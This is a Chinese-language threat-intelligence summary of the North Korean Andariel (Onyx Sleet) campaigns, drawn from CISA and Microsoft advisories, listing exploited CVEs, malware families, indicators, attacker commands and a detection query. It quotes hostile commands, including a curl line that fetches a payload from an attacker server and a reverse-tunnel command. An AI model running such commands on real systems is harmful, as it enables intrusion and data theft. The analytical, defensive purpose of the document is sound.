# [APT] Andariel（Onyx Sleet）劫持企业内部更新与医疗勒索筹资间谍链

* **攻击类型**：APT 漏洞入侵、鱼叉附件（LNK/HTA）与伪造签名软件伪装的双轨间谍窃密及医疗勒索筹资攻击
* **活跃时间与地区**：2014 年起持续活动，本案重点披露 2019 年 9 月—2024 年 7 月（含 2021—2022 年联合勒索波次、2023 年 10 月 TeamCity 漏洞利用波次、2023 年 12 月韩国国防承包商失窃案、2024 年 1—6 月航天国防及韩国教育/建筑/制造机构波次） · 美国、韩国、日本、印度及中东地区（聚焦国防、航空航天、核能、工程、能源及医疗卫生行业） · 2023 年 12 月韩国执法机构披露其针对韩国国防承包商窃取 **超 1.2 TB** 机密数据；超过 15 年间自研 20 余款定制 RAT；2024 年 7 月 25 日美国司法部起诉一名关联成员，美国国务院“正义悬赏”最高悬赏 **1,000 万美元**
* **涉事软件与样本**：
  * **威胁组织**：Andariel（朝鲜侦察总局 RGB 第 3 局，又名 Onyx Sleet、APT45、PLUTONIUM、DarkSeoul、Silent Chollima、Stonefly/Clasiopa、TDrop2；与 Storm-0530 共享基础设施）
  * **恶意家族与定制载荷**：TigerRAT、SmallTiger（`SmallTiger[.]dll`）、DurianBeacon、LightHand、ValidAlpha（又名 BlackRAT）、Dtrack（`"No Pineapple"`）、Dora RAT（Go 语言）、MagicRAT、BottomLoader、NineRAT、DLang、Nestdoor、Atharvan（3RAT）、ELF Backdoor（`OpenSSL-1.0.0-fipps`）、Jupiter、Valefor/VSingle、YamaBot、NukeSped、Goat RAT、AndarLoader、Trifaux（EasyRAT）、KaosRAT、Preft、Andariel Scheduled Task Malware、Maui 勒索软件
  * **开源/两用工具与伪装载荷**：Sliver C2、AsyncRAT、DeimosC2、Lilith RAT、ORVX Web Shell、WSO Web Shell、Mimikatz、Dumpert、ProcDump（伪装 URL：`hxxp://84.38.134[.]56/procdump.gif`）、AdFind、Impacket、Juggernaut、3Proxy、PLINK、PuTTY、Stunnel、SocksTroy、Ngrok、WinRAR、WinSCP、RDP Wrapper（`RDPConf.exe`、`RDPWInst.exe`）、`pvhost.exe`、`notify[.]exe`
  * **伪造代码签名证书**：冒充 `Tableau Software Inc.` 的无效证书（Signer：`INVALID:Tableau Software Inc.`；SignerHash：`6624c7b8faac176d1c1cb10b03e7ee58a4853f91`；CertificateSerialNumber：`76cb5d1e6c2b6895428115705d9ac765`）
  * **C2 域名与 IP**：`americajobmail[.]site`、`privatemake.bounceme[.]net`、`ww3c.bounceme[.]net`、`advice.uphearth[.]com`；IP：`84.38.134[.]56`、`45.155.37[.]101`、`213.139.205[.]151`、`109.248.150[.]147`、`162.19.71[.]175`、`147.78.149[.]201`
  * **代表性 SHA-256 哈希**：
    * TigerRAT：`f32f6b229913d68daad937cc72a57aa45291a9d623109ed48938815aa7b6005c`、`0837dd54268c373069fc5c1628c6e3d75eb99c3b3efc94c45b73e2cf9a6f3207`、`29c6044d65af0073424ccc01abcb8411cbdc52720cac957a3012773c4380bab3`、`fed94f461145681dc9347b382497a72542424c64b6ae6fcf945f4becd2d46c32`、`868a62feff8b46466e9d63b83135a7987bf6d332c13739aa11b747b3e2ad4bbf`
    * LightHand：`f1662bee722a4e25614ed30933b0ced17b752d99fae868fbb326a46afa2282d5`、`1b88b939e5ec186b2d19aec8f17792d493d74dd6ab3d5a6ddc42bfe78b01aff1`、`3098e6e7ae23b3b8637677da7bfc0ba720e557e6df71fa54a8ef1579b6746061`、`8daa6b20caf4bf384cc7912a73f243ce6e2f07a5cb3b3e95303db931c3fe339f`、`7339cfa5a67f5a4261c18839ef971d7f96eaf60a46190cab590b439c71c4742b`
    * ValidAlpha：`c2500a6e12f22b16e221ba01952b69c92278cd05632283d8b84c55c916efe27c`、`c1a09024504a5ec422cbea68e17dffc46472d3c2d73f83aa0741a89528a45cd1`
    * 其余 CISA 披露 SHA-256：`ed8ec7a8dd089019cfd29143f008fa0951c56a35d73b2e1b274315152d0c0ee6`、`db6a9934570fa98a93a979e7e0e218e0c9710e5a787b18c6948f2eedd9338984`、`773760fd71d52457ba53a314f15dddb1a74e8b2f5a90e5e150dea48a21aa76df`、`05e9fe8e9e693cb073ba82096c291145c953ca3a3f8b3974f9c66d15c1a3a11d`、`e3027062e602c5d1812c039739e2f93fc78341a67b77692567a4690935123abe` 等共 31 个 SHA-256 及 122 个 MD5 哈希

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：N-day 漏洞突破与压缩包 LNK/HTA 鱼叉投递

* **行为序列与强迫交互**：
  1. **公网服务漏洞利用（近年主要入口）**：通过公开互联网扫描工具识别目标暴露服务，追踪 NIST NVD 新披露漏洞并迅速武器化，包括 Apache Log4j2（`CVE-2021-44228`）、TeamCity（`CVE-2023-42793`，2023 年 10 月利用并执行远程代码接管服务器管理员权限）、Apache ActiveMQ（`CVE-2023-46604`）、Confluence（`CVE-2023-22515`）、PaperCut（`CVE-2023-27350`）、Citrix NetScaler（`CVE-2023-3519`）、Ivanti EPMM（`CVE-2023-35078`）等，在 Web 服务器部署 ORVX 或 WSO Web Shell 建立初始落脚点。
  2. **韩国本土管理软件定制漏洞链**：在主要针对韩国用户的行动中，利用自研漏洞利用程序攻击远程桌面/管理软件、数据防泄漏（DLP）软件、网络准入控制（NAC）系统及终端检测响应（EDR）产品（CISA 引用 ASEC 披露其曾利用资产管理程序漏洞进行渗透）。
  3. **鱼叉钓鱼附件投递**：向目标发送携带加密或未加密 `.zip` 压缩包的钓鱼邮件，压缩包内藏 Windows 快捷方式（`.lnk`）或 HTML 应用程序（`.hta`）脚本文件（微软检测规则亦覆盖含宏下载外部文件的恶意文档）。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段鱼叉邮件正文或诱饵文档内的具体文字话术。

#### 阶段 2：伪造合法软件签名、扩展名伪装与商业加壳规避

* **行为序列与强迫交互**：
  1. **无效商业证书冒充合法软件**：在 Dtrack RAT 行动及 2023 年 10 月—2024 年 6 月针对多家航空航天与国防机构的 Sliver 植入行动中，将恶意二进制文件签名伪造为 `Tableau Software Inc.`（`INVALID:Tableau Software Inc.`），以在终端安全检查与管理员核查中冒充合法商业软件。
  2. **双扩展与静态资源伪装投递**：通过 `curl` 等原生工具从控制服务器拉取伪装成静态图片或系统组件的载荷，如将 ProcDump 伪装为 `http://84.38.134[.]56/procdump.gif`，或将 `comp[.]dat` 落地为 `c:\users\public\notify[.]exe`。
  3. **加壳混淆与内存执行**：对后期载荷使用 VMProtect（节名 `.vmp0`、`.vmp1`）和 Themida（`.themida` 或随机节名）商业加壳器进行数 MB 级别的重度加壳对抗调试，并尽可能将 SmallTiger（`SmallTiger[.]dll`）、Dora RAT、ValidAlpha（BlackRAT）等二阶段载荷直接加载至内存执行。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段端侧交互弹窗文案（恶意二进制在签名属性层面伪冒显示为 `INVALID:Tableau Software Inc.`，部分载荷内含 `"Microsoft Cooperation"` 拼写伪装字符串）。

#### 阶段 3：计划任务持久化、系统凭据转储与内网横向拓展

* **行为序列与强迫交互**：
  1. **计划任务与离地（LOTL）侦察**：利用 Windows 命令行、PowerShell、WMIC 与 Linux bash 执行即兴侦察（常夹杂英文拼写错误如 `Microsoft Cooperation` 或 `renmae`），高频使用 `netstat -naop`、`netstat -noa`、`systeminfo | findstr Logon` 及 `pvhost.exe` 反向隧道。通过 Scheduled Tasks（如 Andariel Scheduled Task Malware）维持持久化。
  2. **多路凭据窃取**：使用 Mimikatz、Dumpert、ProcDump 窃取内存凭据；修改受控主机设置以强制系统缓存明文凭据；利用 `vssadmin` 创建卷影副本提取 Active Directory 域数据库 `NTDS.dit`，或直接导出注册表配置单元用于离线破解。
  3. **剪贴板/窗口/键盘窃听与 RDP 横向移动**：记录活动窗口标题变化、剪贴板数据与键盘敲击并保存至 `%Temp%` 目录；枚举 SMB 网络共享；利用 `RDPConf.exe`、`RDPWInst.exe`（RDP Wrapper）结合 `net user` 与 `net localgroup administrators` 创建管理员账户并通过 RDP 横向移动。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段涉诈界面文案。

#### 阶段 4：军工核能情报收割与美国医疗机构勒索筹资双轨收割

* **行为序列与强迫交互**：
  1. **国防/核能/工程图纸定向搜索与外传**：利用自定义 `.NET` 文件枚举器及恶意软件按英语和韩语的国防军事关键词扫描主机与共享驱动器，重点窃取重轻型坦克、自行火炮、潜艇与无人水下航行器、战斗机与无人机、导弹与雷达系统、铀浓缩与核电站、造船与机器人机械臂的**合同规范、物料清单（BOM）、项目详情、设计图纸与工程文档**；使用随身携带的 WinRAR 压缩后，通过 3Proxy、PLINK、Stunnel、Ngrok 等隧道绕过 NAT/代理，或直接在受害内网登录攻击者控制的云存储账号、通过 PuTTY/WinSCP FTP 通道外传（2023 年 12 月韩国国防承包商被窃超 1.2 TB 数据）。
  2. **医疗机构勒索筹资与同日双轨攻击**：为朝鲜侦察总局情报行动筹措资金，向美国医疗与公共卫生机构投放 Maui 等定制勒索软件（2021—2022 年曾与 Storm-0530 协作）；联合情报机构观测到攻击者甚至在同一天、针对同一受害实体同时实施勒索软件加密与网络间谍窃密，并染指在线赌博网站以获取经济收益。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段勒索信全文或端侧诱骗话术。

---

### 真实样本静态逆向与代码对抗特征

* **关键命令行与伪装投递特征（CISA AA24-207A 实证命令）**：
  ```bat
  netstat –naop
  netstat –noa
  pvhost.exe -N -R [IP Address]:[Port] -P [Port] -l [username] -pw [password] <Remote_IP>
  curl hxxp[://][IP Address]/tmp/tmp/comp[.]dat -o c:\users\public\notify[.]exe
  C:\windows\system32\cmd.exe /c systeminfo | findstr Logon
  ```
* **关键样本 PDB 路径与硬编码字符串特征（微软 & CISA YARA 规则实证）**：
  * **ValidAlpha (BlackRAT) Go 源码路径**：`I:/01___Tools/02__RAT/Black/Client_Go/Client.go`（与 CISA `Andariel_GoLang_validalpha_BlackString` 规则中的 `I:/01___Tools/02__RAT/Black` 对应），任务函数包括 `main.ScreenMonitThread`、`main.CmdShell`、`main.GetAllFoldersAndFiles`、`main.SelfDelete`。
  * **Atharvan 3RAT PDB**：`D:\rang\TOOL\3RAT`、`Atharvan_dll.pdb`。
  * **TigerRAT C++ 类与日志格式**：`.?AVModuleKeyLogger@@`、`.?AVModulePortForwarder@@`、`.?AVModuleScreenCapture@@`、`.?AVModuleShell@@`；剪贴板与窗口标题记录格式 `(%02d : %02d-%02d %02d:%02d:%02d)--- %s[Clipboard]`、`[%02d : %02d-%02d %02d:%02d:%02d]--- %s[Title]`。
  * **MagicRAT 配置与拼写缺陷**：配置项 `os/windows`、`os/linux`、`os/mac`、`company/microsoft`、`company/oracle` 及拼写错误的命令字 `"renmae"`（与众多样本中的 `"Microsoft Cooperation"` 拼写错误一致）。
  * **NoPineapple / Dtrack 特征**：互斥体 `MTX_Global`，标志字符串 `< No Pineapple! >` 与 `Qt 5.12.10`，信息收集命令 `/c systeminfo > "%s" & tasklist > "%s" & netstat -naop tcp > "%s"`。
  * **RDP 后门部署（Andariel_grease2）**：释放 `c: \windows\temp\RDPConf.exe` 与 `c: \windows\temp\RDPWInst.exe`，配合 `net user` 与 `net localgroup administrators` 提权开户。
* **伪造证书签名校验要素（微软 Sentinel 检测查询）**：
  ```kusto
  let SignerName = "INVALID:Tableau Software Inc.";
  let Signerhash = "6624c7b8faac176d1c1cb10b03e7ee58a4853f91";
  let certificateserialnumber = "76cb5d1e6c2b6895428115705d9ac765";
  ```

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [North Korea Cyber Group Conducts Global Espionage Campaign - CISA AA24-207A](https://www.cisa.gov/news-events/cybersecurity-advisories/aa24-207a)
  * [Onyx Sleet uses array of malware to gather intelligence for North Korea - Microsoft](https://www.microsoft.com/en-us/security/blog/2024/07/25/onyx-sleet-uses-array-of-malware-to-gather-intelligence-for-north-korea)
